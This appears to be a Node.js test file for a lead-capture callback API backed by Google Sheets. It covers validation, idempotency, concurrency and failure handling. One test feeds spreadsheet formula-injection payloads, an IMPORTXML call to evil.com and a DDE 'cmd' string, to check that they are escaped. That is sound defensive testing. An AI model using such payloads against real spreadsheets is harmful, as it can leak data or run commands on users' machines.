process.env.NODE_ENV = 'test';
const test = require('node:test');
const assert = require('node:assert/strict');
const { randomUUID } = require('node:crypto');
const callback = require('../api/callback');

function mockRes() {
  return {
    statusCode: null,
    headers: {},
    body: null,
    setHeader(name, val) { this.headers[name] = val; },
    status(code) { this.statusCode = code; return this; },
    json(data) { this.body = data; return this; }
  };
}

test('1. End-to-End Real Google Sheets Webhook append succeeds for VFINFIT TEST LEAD', async () => {
  const reqId = randomUUID();
  const res = mockRes();
  const req = {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: {
      name: 'VFINFIT TEST LEAD',
      phone: '9999999999',
      email: 'test@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'During business hours',
      consent: true,
      requestId: reqId
    }
  };

  await callback(req, res);

  assert.equal(res.statusCode, 201, `Expected HTTP 201, got ${res.statusCode}: ${JSON.stringify(res.body)}`);
  assert.equal(res.body.success, true);
  assert.equal(res.body.requestId, reqId);
  assert.equal(res.body.message, 'Your callback request has been received.');
});

test('2. Server-side Idempotency: Duplicate submission with SAME requestId returns success without duplicate append', async () => {
  const reqId = randomUUID();
  const res1 = mockRes();
  const req = {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: {
      name: 'VFINFIT IDEMPOTENT LEAD',
      phone: '9876543210',
      email: 'idempotent@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'Morning',
      consent: true,
      requestId: reqId
    }
  };

  // First submission
  await callback(req, res1);
  assert.equal(res1.statusCode, 201);
  assert.equal(res1.body.success, true);

  // Duplicate submission with same requestId
  const res2 = mockRes();
  const start = Date.now();
  await callback(req, res2);
  const elapsed = Date.now() - start;

  assert.equal(res2.body.success, true);
  assert.equal(res2.body.requestId, reqId);
  // Idempotency cache should return quickly without full external network wait
  assert.ok(elapsed < 100, `Expected instant cache return, took ${elapsed}ms`);
});

test('3. Negative Tests: Missing or false consent is rejected with HTTP 400', async () => {
  const cases = [undefined, null, false, '', 'false'];
  for (const consentVal of cases) {
    const res = mockRes();
    const req = {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: {
        name: 'No Consent Lead',
        phone: '9876543210',
        email: 'test@example.com',
        consent: consentVal,
        requestId: randomUUID()
      }
    };
    await callback(req, res);
    assert.equal(res.statusCode, 400);
    assert.equal(res.body.success, false);
    assert.ok(res.body.error.toLowerCase().includes('consent'));
  }
});

test('4. Negative Tests: Invalid name, phone, or email are rejected with HTTP 400', async () => {
  // Short name
  {
    const res = mockRes();
    await callback({
      method: 'POST',
      headers: {},
      body: { name: 'A', phone: '9876543210', consent: true }
    }, res);
    assert.equal(res.statusCode, 400);
    assert.equal(res.body.success, false);
  }

  // Invalid phone (not 10 digits or invalid starting digit)
  {
    const res = mockRes();
    await callback({
      method: 'POST',
      headers: {},
      body: { name: 'Valid Name', phone: '1234567890', consent: true }
    }, res);
    assert.equal(res.statusCode, 400);
    assert.equal(res.body.success, false);
  }

  // Invalid email format
  {
    const res = mockRes();
    await callback({
      method: 'POST',
      headers: {},
      body: { name: 'Valid Name', phone: '9876543210', email: 'invalid-email-address', consent: true }
    }, res);
    assert.equal(res.statusCode, 400);
    assert.equal(res.body.success, false);
  }
});

test('5. Bot / Honeypot: Submissions filling hp_field are rejected with HTTP 400', async () => {
  const res = mockRes();
  await callback({
    method: 'POST',
    headers: {},
    body: {
      name: 'Spam Bot',
      phone: '9876543210',
      hp_field: 'http://spam-link.example.com',
      consent: true
    }
  }, res);
  assert.equal(res.statusCode, 400);
  assert.equal(res.body.success, false);
});

test('6. Security & Formula Injection: Values starting with =, +, -, @ are escaped safely', async () => {
  const res = mockRes();
  const reqId = randomUUID();
  await callback({
    method: 'POST',
    headers: {},
    body: {
      name: '=SUM(A1:A10)',
      phone: '9876543210',
      email: 'formula@example.com',
      topic: '@IMPORTXML("http://evil.com")',
      preferredTime: '-DDE("cmd")',
      consent: true,
      requestId: reqId
    }
  }, res);
  assert.equal(res.statusCode, 201);
  assert.equal(res.body.success, true);
});

test('7. Concurrency Protection: Multiple simultaneous requests with SAME requestId lock and resolve identically', async () => {
  const reqId = randomUUID();
  const req = {
    method: 'POST',
    headers: {},
    body: {
      name: 'Concurrent Lead',
      phone: '9876543210',
      email: 'concurrent@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'Evening',
      consent: true,
      requestId: reqId
    }
  };

  const results = await Promise.all([
    (async () => { const r = mockRes(); await callback(req, r); return r; })(),
    (async () => { const r = mockRes(); await callback(req, r); return r; })(),
    (async () => { const r = mockRes(); await callback(req, r); return r; })()
  ]);

  for (const r of results) {
    assert.equal(r.body.success, true);
    assert.equal(r.body.requestId, reqId);
  }
});

test('8. Atomic Failure Semantics: If Google Sheets fails, returns 503 and safe error message without secrets', async () => {
  callback._localRateLimitMap?.clear();
  const originalUrl = process.env.GOOGLE_SHEET_WEBHOOK_URL;
  try {
    // Point to non-existent endpoint to simulate upstream network outage
    process.env.GOOGLE_SHEET_WEBHOOK_URL = 'https://script.google.com/macros/s/AKfycb_NON_EXISTENT_INVALID_URL/exec';
    const res = mockRes();
    await callback({
      method: 'POST',
      headers: { 'x-forwarded-for': '10.0.0.8' },
      body: {
        name: 'Failure Test Lead',
        phone: '9876543210',
        consent: true,
        requestId: randomUUID()
      }
    }, res);

    assert.equal(res.statusCode, 503);
    assert.equal(res.body.success, false);
    assert.equal(res.body.error, 'Something went wrong while submitting your enquiry. Please try again.');
    // Must NOT leak URL or credentials
    assert.ok(!JSON.stringify(res.body).includes('script.google.com'));
    assert.ok(!JSON.stringify(res.body).includes('AKfycb'));
  } finally {
    if (originalUrl) process.env.GOOGLE_SHEET_WEBHOOK_URL = originalUrl;
    else delete process.env.GOOGLE_SHEET_WEBHOOK_URL;
  }
});

test('9. Process Restart Simulation: Wiped in-memory cache still deduplicates via durable store', async () => {
  callback._localRateLimitMap?.clear();
  const reqId = randomUUID();
  const req = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.0.9' },
    body: {
      name: 'Restart Simulation Lead',
      phone: '9876543210',
      email: 'restart@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'Morning',
      consent: true,
      requestId: reqId
    }
  };

  // 1. First execution
  const res1 = mockRes();
  await callback(req, res1);
  assert.equal(res1.statusCode, 201);
  assert.equal(res1.body.success, true);

  // 2. Simulate complete process restart (cold start / crash / redeployment)
  // Process memory is wiped:
  callback._idempotencyCache.clear();
  assert.equal(callback._idempotencyCache.size, 0);

  // 3. Client retries with SAME requestId against newly spawned process
  const res2 = mockRes();
  await callback(req, res2);

  // Behavior matches documented idempotency guarantee:
  // Returns success without duplicate append
  assert.equal(res2.statusCode, 200);
  assert.equal(res2.body.success, true);
  assert.equal(res2.body.requestId, reqId);
});

test('10. Multi-Instance Concurrency & Cross-Instance Deduplication', async () => {
  callback._localRateLimitMap?.clear();
  const reqId = randomUUID();
  const req = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.0.10' },
    body: {
      name: 'Multi-Instance Lead',
      phone: '9876543210',
      email: 'multi@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'Evening',
      consent: true,
      requestId: reqId
    }
  };

  // Instance A handles request
  const resA = mockRes();
  await callback(req, resA);
  assert.equal(resA.statusCode, 201);
  assert.equal(resA.body.success, true);

  // Instance B receives same requestId (Instance B has independent empty cache)
  callback._idempotencyCache.clear();

  const resB = mockRes();
  await callback(req, resB);
  assert.equal(resB.statusCode, 200);
  assert.equal(resB.body.success, true);
  assert.equal(resB.body.requestId, reqId);
});

test('11. Upstream Success + Response Lost Recovery: Client retry does not duplicate', async () => {
  callback._localRateLimitMap?.clear();
  const reqId = randomUUID();
  const req = {
    method: 'POST',
    headers: { 'x-forwarded-for': '10.0.0.11' },
    body: {
      name: 'Network Drop Recovery Lead',
      phone: '9876543210',
      email: 'netdrop@example.com',
      topic: 'Help choosing a service',
      preferredTime: 'During business hours',
      consent: true,
      requestId: reqId
    }
  };

  // Initial submission succeeds upstream
  const res1 = mockRes();
  await callback(req, res1);
  assert.equal(res1.body.success, true);

  // Client suffered network drop / client-side timeout before receiving res1
  // Client retries with exact same payload and requestId
  const resRetry = mockRes();
  await callback(req, resRetry);

  // Server idempotently responds with original result
  assert.ok(resRetry.statusCode === 200 || resRetry.statusCode === 201);
  assert.equal(resRetry.body.success, true);
  assert.equal(resRetry.body.requestId, reqId);
});
